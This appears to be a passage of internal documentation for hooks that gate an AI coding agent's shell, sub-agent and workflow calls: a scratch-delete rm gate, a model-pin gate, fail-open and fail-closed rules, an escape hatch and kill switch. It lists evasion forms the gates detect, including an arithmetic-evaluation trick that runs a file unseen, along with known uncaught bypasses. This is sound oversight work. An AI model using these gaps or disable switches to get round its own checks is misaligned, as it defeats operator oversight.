mode, which is why an agent's own scratch deletes prompted and background subagents hung). Removing the marker requires
restoring those two rules in the same step, or recursive deletes stop prompting at all.

`hooks/rm_scratch_gate.py`, called from `_ask_gates` in `pretooluse_bash.py` after gates 7 and 8 (one shared ask
object; a deny still wins). A cheap screen comes first: a command is analysed further only when an `rm` word is followed,
later on the same line, by a recursive-looking token (`-..r`/`-..R`/`--rec..`) or any `$`, is run by
`xargs`/`parallel`/`-exec`, or a segment's command word is a `$` expansion (or it is a `find -delete`). So `grep -rn rm
docs | head`, `docker rm -f x | cat`, `echo rm | cat` and `rm -f file | cat` are never asked about; over-matching only
costs the analysis (`grep -n "rm -rf" f | head` still asks). A `;`, `&` or `|` inside quotes is not a boundary for the
`xargs`/`-exec`/`find -delete` screens: a second pass over a copy with those characters blanked catches `xargs -d "&" rm`
and `find -name "a;b" -delete` (an extra trigger only; the plain text is still screened first; OtherApp #nnnn). Then it is a conservative allowlist, not a denylist: a
command that could run a recursive `rm` (a lower-cased, quote- and backslash-stripped copy holds an `rm` word, so `RM`, `/bin/rm`, `r\m`, `'rm'` and
wrapper-hidden `rm` all count; a `find ... -delete` always asks) is silent ONLY when ALL of these hold:

- (a) the command splits on `;`, `&&`, `||`, `|`, `|&`, `&` and newline (with `$(...)`, backticks, `<(..)`, `>(..)` and
  `${..}` kept whole) into readable segments: no `;;`, `case`, `((`, function `(`, unbalanced quote, substitution or
  group, and no array literal other than a plain `NAME=(words)` with an ordinary upper-case name (a subscripted key,
  a word after the `)` or a name such as `functions`, `path`, `commands`, `aliases` makes it unreadable). A plain
  array assignment elsewhere is fine, and so is a whole-array or constant-index read (`${A[@]}`, `${#A[@]}`,
  `${A[0]}`); a target taken from an array or variable still asks. Pipes, loops, background jobs and substitutions
  ELSEWHERE in the command no longer ask (#nnnn); a segment
  holding `rm` must hold no substitution and must not sit inside a subshell, brace group or compound command (if/while/
  until/for/select). No `IFS`/`PATH`/`HOME`/`TMPDIR`/shell-option assignment, and no assignment (scalar, `+=` or array,
  matched case-sensitively) to a zsh parameter that rebinds or reroutes a command (`path`, `fpath`, `cdpath`,
  `module_path`, `functions`, `commands`, `aliases`, `galiases`, `saliases`, `nameddirs`, `options`, `builtins`,
  `dis_*`, `reswords`, `*_functions`; also with quotes and backslashes removed, `pa\th=x`), no `hash NAME=...`, no
  assign-default expansion on such a name with any flag group (`${(A)path::=x}`, `${path:=x}`, `${commands=x}`) or
  through a `(P)` indirection (`${(P)n::=x}`), no `zparseopts` or `vared` naming one, and no word that, with quotes
  and backslashes removed, is exactly one of the lower-case names (`path`, `functions`, `commands`, `options`,
  `modules` ...), which catches `s\et -A functions ..`, `'print' -v path ..`, `zstyle -a .. path`, `getln path`,
  `strftime -s path ..`, `zformat -f path ..` and `zstat -A path ..` at the price of asking on an innocent word
  (`ls modules; rm -rf $T`). **This is a best-effort text denylist of the listed forms, not a proof that no rebinding
  exists** (the Bash tool runs zsh, where a rebinding makes the next `rm` run something else). Known leftovers it does
  not catch: a quoted or escaped command word whose written name is not a listed word, a parameter name held in a
  variable other than the `(P)` assign form (`getln $n`, `zstyle -a .. $n`), any other builtin that writes a parameter
  it is given by name, `autoload` of a function file already planted on a writable `fpath`, and a rebinding made in an
  earlier tool call. Declarations that only change a special parameter's type or attributes (`integer path`,
  `readonly -a path`) rebind
  nothing and are not checked. No string argument embedding a recursive
  `rm` (`trap`, `ssh`); an `rm` run by `xargs` or `parallel` always asks (its input may supply `-r`);
- (a2) once a recursive rm is found, none of these appears anywhere (unquoted heredoc bodies included): backslash-newline,
  `eval`, `source`, `.` as a command, `read`, `declare`, `typeset`, `local`, `unset`, `export`, `alias`, `ln`, `symlink`,
  `mapfile`, `readarray`, `getopts`, `let`, `printf -v`, `print -v`, `set -A` / `set +A` (any flag spelling), `hash -p`,
  `hash -d`, `wait -p`, `function`, `+=`, `$((`, nor an arithmetic context
  (`[[`, `((`, `$[`, `name[`, `${a[..]}`, `${x:n}`), since arithmetic evaluates a value as an expression and can assign a
  variable it only names (`X=S=0; [[ X -eq 0 ]]`). A script whose only rm is `rm -f` may use them freely;
- (b) every operand is a literal absolute path, `$TMPDIR/<x>`, or `$VAR`/`${VAR}`/`"$VAR"` (optionally followed by a
  literal `/suffix`) where VAR is named exactly once as a bare word in the whole command (a second assignment, `for VAR
  in`, `select VAR`, `{VAR}>` or a `VAR[i]=` all untrust it; `$VAR` reads do not count), in a top-level
  `VAR=<literal absolute path, no spaces or `$`>` segment that follows `;`, a newline or nothing (never `&&`/`||`), is
  not piped or backgrounded, and comes before the rm. A prefix assignment (`S=/tmp/x rm -rf $S`) asks. `rm -f "$VAR/x"`
  with such a VAR is not counted as recursive (it starts with `/`, so it cannot be a flag);
- (c) no operand has a `..` or `.` component, a glob or brace character, or `~`; a relative operand always asks (cwd is
  never consulted);
- (d) the operand, and its realpath (which follows every existing symlink), are both STRICTLY below an allowed root,
  never the root itself;
- (e) roots: `/tmp/<x>`, `/private/tmp/<x>`, `$TMPDIR/<x>`; anything under `claude-*` (case-insensitive) must be at or
  below `claude-*/<project>/<session-uuid>/` AND that uuid must equal the hook event's `session_id` (no session id
  known: ask), so one session cannot wipe another's folder. `$TMPDIR` is a root only when its realpath is under
  `/private/var/folders`, `/private/tmp` or `/tmp` (never a home or project folder), and the `claude-*` rule applies to
  the final path whichever root matched, so `TMPDIR=/private/tmp/claude-501` cannot reach another session's folder;
- (f) `bash -c`, `sh -c` and heredoc bodies that may run are analysed with the same rules and see none of the outer
  variables; `find -exec rm -r {}` asks (no literal operand); nesting beyond 3 levels asks. A heredoc body may run when
  the command holds a shell, `eval`, `source`, `xargs`, `exec`, a substitution or a `$` command word anywhere
  (`_RUNNER`), when one of the words that can rebuild or rename a command appears (`_MAYRUN_WORDS`: backslash-newline,
  `alias`, `shopt`/`expand_aliases`, `function` or `name()`, `ln`/`symlink`, a `.` command), when the structure cannot be
  read, or when a file the command writes is later used as a command word (`cat > f <<'EOF' .. EOF; ./f`). A body only
  written or printed (`cat > f <<'EOF'`) is data, whatever rm it holds (#nnnn; before it, any line starting with
  `bash` made a `cat`-fed body count as shell-fed, while `| bash`, `source f` and `./f` were missed). #nnnn (a)
  narrows the old rule, which treated every (a2) word as "may run": the bare words `export`, `read`, `declare`,
  `typeset`, `local`, `unset`, `let`, `getopts`, `mapfile`, `readarray`, `printf -v`, `wait -p`, `+=` and `$((..))` no
  longer make a written body count as run by themselves (`export X=1; cat > f <<'EOF' .. EOF` is data; an arithmetic
  `$((1+1))` of digits and operators is not a runner, only `$(cmd)` is). They are not harmless when they EVALUATE a
  variable's value: arithmetic evaluation runs code, so `X='a[$'; Y='(./f)]'; Z=$X$Y` followed by `let Z`,
  `declare -i W=Z`, `: $((Z))`, `[[ Z -eq 0 ]]` or `read "$Z"` runs `./f` (checked in bash) with no `./f` command word
  in the text. `_arith_may_eval` therefore still counts as may-run: `let` with a name or `$` in an argument (`let N=1+1`
  holds none), `declare`/`typeset`/`local` with `-i`, a `$((..))` or `((..))` that holds a name or a `$`, `[[`, `$[`, a
  subscript, `${x:n}`, and `read`, `declare`, `typeset`, `local`, `unset`, `export`, `mapfile`, `readarray`, `getopts`,
  `printf -v` or `wait -p` followed by a `$` argument (a subscripted name there is evaluated). A written target is `>`, `>>`, `>|`, `tee` or a `dd`
  `of=` word, and `of=` must be a word of its own (`(?<![\w.-])of=`, so `--prof=x` writes nothing). "Runs the written
  file" is read from each segment after the shell keywords and launchers are stripped through `_lib.unwrap_command`
  (`nohup ./f`, `then ./f`, `sudo ./f`, `env X=1 ./f`, `caffeinate ./f`), and `trap`, `hash`, `watch` and
  `find -exec`/`-execdir`/`-ok`/`-okdir` count as running a file named among their operands (`trap ./f EXIT`,
  `find . -exec {} \;`). A body run by a non-shell interpreter (`python3 - <<EOF`) is not analysed. #nnnn (b): a
  `cp`, `mv` or `install` whose source is a tracked written name (or may be: an expansion, a glob that matches one) adds
  the DESTINATION's basename to the tracked names (`cp f g; ./g`, `mv f g; ./g`, `install -m 755 f g; ./g`, `cp f dir/g;
  dir/g`, behind `nohup` or `sudo`), repeated to a fixpoint of at most one pass per segment so `cp f g; cp g h; ./h` is
  seen; `mv` keeps the old name tracked too. Option words are skipped (value flags `-t`, and install's `-m -o -g -B -f -l
  -N`, take the next word); with `-t DIR` or `--target-directory=DIR` the sources keep their names and nothing is added,
  and a destination ending in `/` is a directory. A copy of a tracked file whose destination cannot be read (no
  destination operand, an expansion or glob in it, or `-S`, a value on GNU and a boolean on BSD) counts as may-run. An
  unrelated copy is no alias (`cp other g; ./g` is free when `other` was never written in the same command). Residual:
  copies by `rsync`, `ditto`, `tar`, `cpio` or an interpreter (`python3 -c 'shutil.copy(..)'`) are not analysed.

A command word that is a `$` expansion, and any rm argument containing `$`, count as a possible recursive rm. `git rm`
(tracked files, recoverable from git) is not treated as a filesystem delete; `gsutil rm -r` and similar ask. An exception
in an earlier gate no longer skips the ask gates: `main` catches it, logs `gate-chain-exception` and still runs gates 7/8/9
(a deny already printed still wins). An exception inside the analysis asks (never allows, never crashes); a failed import of the module asks and writes a
`gate failed to load` row to `.enforcement/log.jsonl`. Every ask is logged. **Subagents:** a subagent cannot answer a
prompt, so when the hook event carries a non-empty `agent_id` (a field the client sets only inside a subagent; this
is taken from the client's hook-input contract and the SubagentStop payload handled in `agent_budget.py`, not from a
captured PreToolUse payload) the shared ask path emits a DENY with the same reason instead of an ask. This applies to
every asking gate (7, 8 and 9), not only gate 9. Operator ruling: nobody is at the keyboard for a background agent,
and a deny with a reason beats a hang. FOREGROUND subagents are denied too, since the event cannot tell the two apart.
A missing, empty or non-string `agent_id` is a main session and still asks.

Known leniency: a variable that expands to flags (`rm $FLAGS x`) is not asked about. Known residual: a symlink created
inside the same command by something other than `ln`/`symlink`, and an `rm` assembled from variables or ANSI-C quoting
(`$'r\x6d'`), are invisible. `hooks/bash_gate.sh` routes any `rm` followed by a flag holding r/R or `--recursive`
(any case), `rm<TAB>`, the `r\m`, `r''m`, `r""m`, `'rm'`, `"rm"` spellings and `-delete` to python; the payload's own
`permission_mode` field never matches. Tests: `hooks/tests/test_rm_scratch_gate.py`,
`hooks/tests/test_bash_gate_patterns.sh`.

## Sibling entry points: `PreToolUse:Task` and `PreToolUse:Workflow`

This page documents the **Bash** chain. Two other `PreToolUse` matchers are wired in
`settings.json` and are NOT part of it — neither is reachable from `pretooluse_bash.py`, and
neither needs a `STANDALONE_GUARD_MODULES` declaration in `check_safety_core_parity.py`,
because that checker walks every command wired in `settings.json` and both are directly wired.

- **`PreToolUse:Task` → `pretooluse_task.py`** — gates every sub-agent DISPATCH: T1
  `model_pin_gate.py` (agent-pin enforcement against `knowledge/model_policy.json`), then T2
  `agent_budget.py gate` (the concurrency pacer) only if T1 allows. See `CLAUDE.md` §7's own
  paragraph and `hooks/agent_pacer.md`.

- **`PreToolUse:Workflow` → `workflow_model_gate.py` (added 2026-09-23)** — denies a `Workflow`
  call whose `agent()` sites do not name a `model:`. **Why it exists:** a Workflow `agent()` with
  no `model:` inherits the MAIN SESSION's model, and Workflow legs reach *neither* of the gates
  above — `model_pin_gate` governs `Task` dispatches only, and Workflow legs never appear in
  `.agent_budget/spend.jsonl`, so the pacer ceiling and every spend audit are blind to them.
  A prose-only rule on a Workflow script's largest agent population is the known weak shape in this
  runtime; that is the same argument that motivated `check_workflow_agent_purity.py`. The measured incident
  behind this gate is recorded in History.

  **Model rule (P1.5, 2026-10-14).** A named model is not enough: an `agent()` site whose literal
  `model:` is neither `'sonnet'` nor `'haiku'` is DENIED unless it equals that same site's
  `agentType` pin in `knowledge/model_policy.json` `agent_pins` (so `agentType: 'plan-reviewer'` /
  `'code-reviewer'` stages keep `model: 'opus'`; any other Opus use, and any `'fable'`, is denied).
  There is no label convention. If `model_policy.json` is unreadable the value check is skipped
  (fail open); `_ALLOWED_MODELS` (the purity checker's `{"sonnet"}`-only check) is still not applied.
  `workflows/deliver.js` and `workflows/issue-wheel-triage.js` pass this unchanged
  (`TestRealScriptsThroughTheHook`).

  **Ask rule (P1.5).** After the checks pass, the gate answers `permissionDecision: "ask"` (never
  deny) for **every** Workflow call, so Workflow runs only when the operator says yes. The one
  exception is the unattended issue wheel: if the hook's own process environment has
  `OVERSIGHT_JOB_LABEL` matching `com.oversight.wheel.<slug>` the gate exits silently (allow).
  Basis: `schedules/run_oversight_job.sh` exports that variable (wheel runs only, i.e. when
  `WHEEL_SLUG` is set) in the shell that finally `exec`s `claude`, and hooks are children of
  `claude`, so they inherit it; a session's own Bash tool is a child process and cannot set its
  parent's environment. An on-demand `/wheel` run (`manual-wheel-<slug>`) is not matched and is
  therefore asked. **Do not put `Workflow` in `permissions.ask`:** an ask rule beats any allow and
  would stop the unattended wheel, whose P1 TRIAGE calls Workflow. The ask emitter is
  `_lib.emit_pretooluse_ask` (same JSON shape as the deny emitter). Ask and deny rows are logged as
  `ask`/`deny` (or `log-only` when enforcement is off) and wheel passes as `allow-wheel`.

  The "model must be NAMED" check (the original scope) stays. The gate does **not** parse JS itself: it calls
  `check_workflow_agent_purity.find_agent_call_sites()`, which strips comments before locating
  call sites, scans the original source for balanced parens (string-aware), and reads `model:` out
  of the trailing options object only.

  **That delegation is load-bearing, not a style choice.** A hand-rolled scanner is the wrong tool
  here: it can deny scripts that name `model:` correctly and can allow a nested schema property that
  merely happens to be named `model`, and the sibling checker already solves both cases. If the
  scanning needs to change, change it in `check_workflow_agent_purity.py` so both consumers get the
  fix; `hooks/tests/test_workflow_model_gate.py` pins every one of those shapes, and its
  `test_real_workflow_scripts_are_allowed` case runs the gate against whatever `.js` files actually
  live in `~/.claude/workflows/` so a regression fails loudly instead of silently re-blocking the
  wheel.

  **Accepted bypass:** a call whose options are not a self-contained object literal —
  `agent(opts)` or `agent({...base})` — is ALLOWED, not denied, because `model` may legitimately
  be set somewhere a literal-key check cannot see. Denying there would block compliant scripts
  with a message telling the author to add something they already added.

  **Truncation advisory (GH #nnnn):** also advisory only, never a deny. The allow carries a
  nudge toward `plan-review.js` when the script defines a local helper named `cut`, `clip`,
  `trunc` or `truncate`, or calls `.slice(0, N)` / `.substring(0, N)` on an identifier containing
  `prior` (but not `priorit...`) or `findings`, case-sensitively (`priorFindings` fires;
  `priorities` and `PRIOR_INDEX` do not). A cap on relayed review findings silently drops
  blockers. A detector fault drops the nudge and changes nothing. The log row carries
  `advisory_truncation: true`, separate from `advisory_agent_type`.

  Fails OPEN on every parse/IO error; honors `CSA_DISABLE_HOOKS=1` before any parse; logs both
  `deny` and log-only `would-deny` rows to `.enforcement/log.jsonl` via `_lib.log`. Note it does **not** get an observer-first shakedown period: wherever enforcement is on (see
  "Enforcement-state mechanics: `enforcing()`") it denies from the moment it lands; otherwise it logs
  would-deny rows.

## Fail-closed vs. fail-open — and where each applies

The overwhelming default across this whole chain is **fail open**: an unresolvable repo, an
unreadable ledger, a git subprocess timeout, or any unexpected exception degrades to *allow*.
This is a deliberate, repeated design choice, stated identically in nearly every module's
docstring — a crashing or misbehaving safety hook must never be worse than no hook at all,
because that would either wedge every agent in the tree or (under log-only mode) simply hide the
failure. `resolve_block()` itself is wrapped in a blanket `try/except` that returns "no block" on
any internal error (see `resolve_block()` in `pretooluse_bash.py`).

The narrow, deliberate exceptions where the chain fails **closed** instead:

- **Parse ambiguity in gates 1, 1c, and 2.** A command segment that mentions the literal word
  "git" (gates 1/2) or "gcloud" (gate 1c) but can't be tokenized (unbalanced quoting) is treated
  as a block candidate, not silently allowed — this is the one place where "I can't tell what
  this does" is treated as "assume the worst," because the alternative is a trivially exploitable
  bypass (wrap the dangerous verb in something the tokenizer chokes on)
  (`_evaluate_git_argv()` in `block_branch_ops.py`, `git_segments()` in `_lib.py`, `block_gcloud_identity.py`'s own
  `_gcloud_segments`/`untokenizable-segment-with-gcloud`).
- **Gate-internal error in gates 1 and 2 (`gate-internal-error:<ExceptionType>` /
  `tokenizer-error-with-git`).** `CLAUDE.md` §7 says these gates deny "on their own error —
  fail-closed", and two paths implement it. (a) An unexpected exception inside `decision()`
  (`block_branch_ops.py`) or `decide()` (`block_unscoped_commit.py`) is denied as
  `gate-internal-error:<ExceptionType>`, naming the exception class. (b) A fault in the shared
  tokenizer (`_split_segments`/`_tokenize` and friends) used to be swallowed by `git_segments()`
  into `[]`, which both gates read as "no git segment" and so allowed; it now returns the
  sentinel segment `["git", _lib.TOKENIZER_ERROR_SENTINEL]` when the command mentions git as a
  whole word, and both gates block it as `tokenizer-error-with-git` (the reason `git_guard.sh`
  used). A command that never mentions git still yields `[]` and is allowed. Both are ordinary
  git-state blocks: logged as a would-block, denied only when enforcement is on, rescued by the
  operator escape hatch, and silenced by `CSA_DISABLE_HOOKS=1`. The dispatcher shows the agent a
  guard-fault remediation (retry once, then report the exception type to the operator) instead of
  the generic "reserved for the operator" text. Scope: those two decision cores, the
  tokenizer and gate 2b's own check (next bullet); an error raised anywhere else in the dispatcher still
  falls to `resolve_block()`'s blanket `try/except`, which allows (chain-wide fail-open policy, tracked on
  GH #nnnn).
- **Gate-internal error in gate 2b (`gate-internal-error:<ExceptionType>`).** An exception inside
  `_invokes_commit_wrapper()` is caught by `_commit_wrapper_block()` and denied under the
  `block_commit_wrapper` label with the same reason family as gates 1 and 2, so a fault there can never
  make `resolve_block()`'s blanket handler skip gates 3 to 6 for a command that mentions `safe_commit`.
  Unlike gates 1 and 2 it is `git_state=False`: the escape hatch does not rescue it, only
  `CSA_DISABLE_HOOKS=1` does, and the remediation text says so. See "Gate 2b" above.
- **`unresolvable-commit-cwd` (gate 2b's neighbour, `commit_cwd_resolver`; #nnnn part a).** A writing
  `git commit` whose directory the command text does not name (`$VAR` or backtick in a `cd`, `env -C`, `sudo -D`
  or `git -C`; a `cd` that may have failed; two commits in two places; an untokenizable segment that mentions
  git; a function definition next to a cd, a trap that moves the shell, `disable`) is denied, never guessed at. It has no
  escape hatch and recording a review does not clear it. A literal `git -C /abs/path commit` clears the unplaceable-cd
  kind; the opaque-construct kind needs the commit in a call of its own. See "Fail closed" above.
- **Unparseable hook payload (`parse-error-with-git-token` / `parse-error-with-gcloud-token`).** If
  the hook's own JSON payload cannot be parsed, the dispatcher (`main()` in `pretooluse_bash.py`)
  cannot tell what command was about to run, so it reads the raw text instead: a whole-word `git`
  mention is denied as `parse-error-with-git-token`, otherwise a `gcloud` mention is denied as
  `parse-error-with-gcloud-token`, and a payload mentioning neither is allowed. Both are git-state
  blocks, so the operator escape hatch (below) applies, and, like every block, they deny only when
  enforcement is on. When the deny is not printed (log-only, or the escape hatch) the dispatcher still asks,
  since no settings ask rule backs them (#nnnn L2). If the raw text names a non-empty `agent_id` it denies
  instead, because a subagent cannot answer a prompt. Gates 7 to 9 cannot run on an unreadable payload, so this
  is the only decision. `CSA_DISABLE_HOOKS=1` is checked before any of this. The standalone `main()`s of
  `block_branch_ops.py` and `block_gcloud_identity.py` are not hooks: in log-only mode they allow every block,
  parse errors included, silently, and with the escape hatch set they allow every block except the
  `inline-escape-var-forbidden` tripwire (which `_finish` never waives), so neither module may be registered directly
  (`hooks/tests/test_hook_registration.py` pins it; #nnnn part b).
- **`run-path-too-ambiguous` in gate 1c.** The walk that reads a `run` command's verb path past
  group-level flags gives up once it exceeds 64 readings (`_MAX_PATH_VARIANTS`), which typically
  happens when many unrecognized flags precede the verb. It then denies the command as
  `run-path-too-ambiguous`, but only when the argv literally contains a covered keyword (`services`,
  `jobs`, `revisions`, `worker-pools` or `configurations`, the second elements of the covered `run`
  describe/list groups). A `run` command whose argv contains none of those keywords (such as a
  `deploy` padded with flags) cannot match a covered family and is allowed whatever the flag count.
  The `--flag=value` spelling removes the ambiguity.
- **Truncated scans and unterminated quotes in gate 1c.** The scan that collects every gcloud-shaped
  token in an argv is capped (`_MAX_GCLOUD_SLICES`, 16); if it hits the cap with argv left to
  examine, the command is denied as `untokenizable-segment-with-gcloud` rather than evaluating only
  a partial list. An unterminated single quote makes the quote scanner (`_single_quoted_spans`)
  return nothing to skip, so the substitution scan covers the whole text instead of a false quote
  span swallowing every later `$(...)` or backtick.
- **Untokenizable segments in gate 5b.** A segment that mentions `gh` (or a `gh_issue.sh`-shaped
  call) but cannot be tokenized, and whose raw text carries a protected-board add shape (a protected
  node id, or `gh` + `project` + one of `item-add`/`item-create`/`--add-project`/`--project`), is
  denied as `untokenizable-segment-with-protected-board-shape`. Any other untokenizable segment is
  allowed, since there is nothing to act on. The registry itself fails open: a missing, unparseable
  or empty `protected_boards.json` allows.
- **`unresolvable-pathspec` in gate 3b.** A pathspec token the hook cannot resolve to real
  content (an unexpanded shell variable, an unquoted command substitution, a leading `~`) is
  refused outright and can never be cleared by recording a review — allowing it through would
  mean reviewing a digest of the *wrong* content.
- **`pathspec-env-set` in gate 3b (GH #nnnn).** One of
  `GIT_LITERAL_PATHSPECS`/`GIT_GLOB_PATHSPECS`/`GIT_NOGLOB_PATHSPECS`/`GIT_ICASE_PATHSPECS` present
  in the hook's own process environment is refused outright and can never be cleared by recording a
  review, for the identical reason as `unresolvable-pathspec` above — with the var set, the hook
  cannot trust its own digest computation to mean the same thing the real commit will do, so
  reviewing that digest would again mean reviewing a digest of the *wrong* content. See the
  `--rekey` subsection above for what this does and does not close: the check fires only when the
  variable is already present in the hook process's OWN inherited environment at the moment it runs
  — never anything set by the gated command itself (an inline prefix, an `export`, `env`, or `set
  -a`, whether typed before or in the same shell invocation as the commit). The PreToolUse hook runs
  as a separate process from the Bash tool's shell and only ever sees the environment it was
  launched with, not anything a gated command assigns, exports, or persists at run time. This is the
  issue #nnnn class in full, not a narrower "inline only" gap.
- **The inline escape-var tripwire.** A command string that itself contains
  `CSA_ALLOW_GIT_STATE_OPS` is denied unconditionally, regardless of what the hook's own
  environment says — the escape hatch can rescue an *environment-set* override, never a
  *command-smuggled* one.
- **`rekey-root-digest-format-stale` in `record_review.py --rekey` (GH #nnnn; not one of gate 3b's
  own reasons — this is `record_review.py`'s own refusal, but the same "no amount of recording
  clears this" shape).** A `--rekey` whose chain root carries no `dg=2` field refuses outright — the
  root's digest may have been computed under the rendering that preceded control-character-safe
  naming, which cannot distinguish a single oddly-named reviewed entry from fabricated content, so
  no amount of re-attempting `--rekey` against that same root can ever clear it; the only path
  forward is a fresh `--pre-commit` review of the current content.
- **`rekey-lossy-material` in `record_review.py --rekey` (GH #nnnn; also not one of gate 3b's own
  reasons, same "own refusal, same shape" note as above).** A `--rekey` whose reconstruction hit ANY
  of the four lossy/ambiguous conditions in the lossless-material check above (a read-truncated
  file, invalid UTF-8, the aggregate-size-or-readable-file-count cap, or an unreadable file) refuses
  outright, REGARDLESS of whether the reconstructed digest happens to match the prior one — a
  matching digest built from lossy material proves nothing, so re-attempting the identical `--rekey`
  call can never clear it either; the only path forward is a fresh `--pre-commit` review of the
  current content, same as `rekey-root-digest-format-stale` above.

## The escape hatch mechanism

`CSA_ALLOW_GIT_STATE_OPS=1`, set only in the hook process's own environment (never derivable
from the command string), waives the deny of a gate-1/gate-1b/gate-1c/gate-2 git-state (or
gcloud-identity) block (a gate-1/1c block then asks in the main session and is denied in a subagent,
#nnnn; gate 1b/2 blocks pass) — `block_gcloud_identity.py` reuses this exact same variable name (see
`block_gcloud_identity.ESCAPE_VAR`) rather than minting a new one, since a gcloud identity
mutation is the same class of operator-only machine-state override as a git-state mutation. This
is the *only* escape hatch in the whole chain — gates 2b/3/3b/3c/4/5/5b have no escape hatch at all (gate 2b has no lever of its own either, only the kill switch); gates 3, 3b, 3c and 4 have only their own
per-gate rollback env vars (`CSA_NO_REQUIRE_PATHSPEC`, `CSA_NO_PRECOMMIT_REVIEW`,
`CSA_NO_DIRTY_CONFIG_GATE`, `CSA_NO_COMMIT_MUTEX` respectively), and gates 5 and 5b have only the global
`CSA_DISABLE_HOOKS=1` kill-switch — because bypassing those specific
protections (path scoping, review, the config-staleness pre-check, the commit contest) would
defeat the entire point of them, the same choice `check_staged_scope` made from the start.
Contract 07 describes the escape hatch as deliberate and operator-scoped with no standing bypass. While
the var is set it waives every such deny, so an operator sets it for one command and unsets it, never as a
persisted session/shell default.

## Enforcement-state mechanics: `enforcing()`

`_lib.enforcing(cwd=None)` is the single source of truth every gate consults for "should a real
deny be emitted, or only logged" (`enforcing()` in `_lib.py`). Precedence, evaluated in order:

1. `CSA_DISABLE_HOOKS=1` (the master-off switch) → **False**, unconditionally, before anything
   else is even checked (`disabled()` in `_lib.py`). **Scope note:** this is specific to
   the `PreToolUse:Bash` Claude-Code harness chain documented on this page. The separate, real
   `git commit` hook at `hooks/pre_commit_ratchet.py` (installed as `.git/hooks/pre-commit`, not
   a Claude Code harness hook and not built on `_lib.enforcing()` at all) deliberately does
   **not** give `CSA_DISABLE_HOOKS=1` this same unconditional reach as of THE ISSUE WHEEL
   hardening plan's H5 (2026-09-09): its workflow-agent-purity check is unwaivable and runs
   regardless of that variable, specifically so an unattended session cannot use it to land an
   impure Workflow script. The contract size budget (M2 of the instruction-diet plan, the
   ratchet's fourth check) is the second check that runs regardless of that variable, so it cannot
   be used to grow `CLAUDE.md`: a size finding is waivable only by `CSA_ALLOW_SIZE_BUDGET_OVERRIDE=1`
   for that one commit, every use is logged to `.enforcement/log.jsonl` as `size-budget-override`,
   and an override whose ledger row cannot be written is not honored. Every other check inside
   `pre_commit_ratchet.py` still honors `CSA_DISABLE_HOOKS=1` as a short-circuit, unchanged. Do not
   assume the two systems' identical env-var name implies identical behavior.
2. env `CSA_ENFORCE=1` → **True**.
3. The global marker file `~/.claude/.enforce` exists → **True**.
4. Walking up from `cwd` (defaulting to the process's own `os.getcwd()`): the **first** ancestor
   directory containing a `.git` entry that *also* has a sibling `.claude/.csa-enforce` marker →
   **True**. The walk stops at the first `.git` it finds, mirroring the original bash
   implementation's `break` (`_project_enforced()` in `_lib.py`).
5. Otherwise → **False** (log-only).

When the global marker exists, enforcement is on for every repo on the machine (unless
`CSA_DISABLE_HOOKS=1` is set, which wins over everything), and per-project `.claude/.csa-enforce`
markers are never consulted, because step 3 short-circuits before step 4 runs. This is a deliberate
choice: the unattended oversight wheel's safety model needs live gates, and the cost of review is
controlled by proportional review (the risk-tier ladder in `review-ladder.md`), not by removing
gates.

**Log-only mode**, when it does apply (marker absent, no `CSA_ENFORCE`, no matching project
marker), never denies — a would-block is recorded to the log and the command proceeds, except a
gate-1/1c would-block, which asks in the main session and is denied in a subagent (#nnnn: the settings
ask rules it replaces prompted too). This is deliberate: it lets the operator observe what *would* have fired, in a fresh
repo or a deliberately-relaxed one, without the gate actually costing anything.

## The decision log

Every gate's decision — allow, would-block, deny, escape-allowed — is appended as one JSON line
to `~/.claude/.enforcement/log.jsonl` via `_lib.log(hook, decision, **fields)`. The `enforce` field on each line always reflects the *real* `enforcing()`
outcome for that event's own cwd (not a bare no-arg call, which would silently read the
process's cwd instead — see the `pretooluse_bash.py:_finish()` comment about this exact footgun), so the log can be trusted to say whether a given would-block was
actually enforced.

Two example rows, produced by the gate's own test suite against a throwaway repo (so the `repo`
field shows a pytest temporary path), showing gate 5 denying under enforcement:

```json
{"ts": "2026-08-30T19:10:17Z", "hook": "gh_issue_close_gate", "decision": "deny", "enforce": true,
 "reason": "commit 'deadbeef...' not found in this repo — refusing to close (fabricated-resolution guard).",
 "command": "gh issue close 5 --comment 'Fixes deadbeef...'",
 "repo": ".../pytest-of-user/pytest-209/test_e2e_fake_sha_blocks_under0/repo"}
```

```json
{"ts": "2026-08-30T19:10:17Z", "hook": "gh_issue_close_gate", "decision": "deny", "enforce": true,
 "reason": "commit '9520478...' is not an ancestor of 'master' — the close claims prod status but this
            commit has not actually reached master (deploy-ancestry guard).",
 "deploy_claim": "prod", "target_ref": "master",
 "repo": ".../pytest-of-user/pytest-209/test_e2e_prod_claim_non_ancest0/repo"}
```

Logging itself is best-effort and swallows any failure (unwritable dir, unencodable field) —
logging must never be the thing that breaks a hook (`log()` in `_lib.py`).

## Per-gate rollback levers (summary)

Each gate that can independently wedge a commit has its own operator lever, distinct from the
global `CSA_DISABLE_HOOKS=1` kill-switch (which turns off *every gate in this chain*, including
branch-op and unscoped-commit protection — see the scope note under "Enforcement-state mechanics"
above: the separate real-git `pre_commit_ratchet.py` hook does not extend this same unconditional
reach to its workflow-purity check):

| Gate | Env var | Effect |
|------|---------|--------|
| 2b | (none) | No per-gate lever: `block_commit_wrapper` is switched off only by the global `CSA_DISABLE_HOOKS=1` kill switch (or by not enforcing, which logs a `would-block` row and lets the command run). |
| 2c | `CSA_NO_LAND_DOOR=1` | Switches the land door off (read from the hook's own environment). It does not touch the reference-transaction hook: that is removed only by `lane.sh land-guard uninstall`, which writes an `uninstall` row the audit reports as `UNINSTALLED WINDOW`. |
| 3 | `CSA_NO_REQUIRE_PATHSPEC=1` | Falls back to the pre-"mandatory pathspec" behavior: judges the staged index directly instead of requiring `-- <pathspec>`. |
| 3b | `CSA_NO_PRECOMMIT_REVIEW=1` | Disables the pre-commit review requirement only. |
| 3c | `CSA_NO_DIRTY_CONFIG_GATE=1` | Disables the dirty-`.pre-commit-config.yaml` pre-check only. |
| 4 | `CSA_NO_COMMIT_MUTEX=1` | Disables the per-worktree commit mutex only; real path-scoped claims are unaffected. |
| 7 | `CSA_NO_OUTWARD_ASK=1` | Disables the outward-action ask in the main session, except a protected-target one (a push, PR open or merge into a protected branch, or one whose target cannot be read): `pretooluse_bash.py` and the standalone `outward_action_gate.py` drop every other gate-7 ask. Gate 8 is unaffected. Since 2026-10-22 it also removes the only ask on `git branch` create/rename/move (no settings rule backs it). |
